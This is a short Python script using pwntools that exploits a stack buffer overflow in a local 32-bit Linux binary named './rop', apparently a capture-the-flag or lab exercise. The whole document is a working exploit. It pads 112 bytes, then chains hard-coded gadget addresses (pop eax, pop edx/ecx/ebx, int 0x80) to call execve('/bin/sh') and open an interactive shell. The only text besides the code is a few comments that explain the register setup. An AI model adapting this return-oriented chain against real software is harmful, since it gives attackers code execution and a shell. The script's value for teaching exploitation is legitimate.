from pwn import *

context(arch='i386', os='linux', log_level='debug')

p = process('./rop')

offset   = 112
binsh    = 0x080be408       # "/bin/sh"
pop_eax  = 0x080bb196       # pop eax ; ret
pop_3reg = 0x0806eb90       # pop edx ; pop ecx ; pop ebx ; ret
int80    = 0x08049421       # int 0x80

# execve("/bin/sh", 0, 0):
#   eax = 0xb (syscall number)
#   ebx = binsh, ecx = 0, edx = 0
payload = flat(
    b'A' * offset,
    pop_eax,
    0xb,
    pop_3reg,
    0,              # -> edx (第 1 个 pop)
    0,              # -> ecx (第 2 个 pop)
    binsh,          # -> ebx (第 3 个 pop)
    int80
)

p.sendline(payload)
p.interactive()
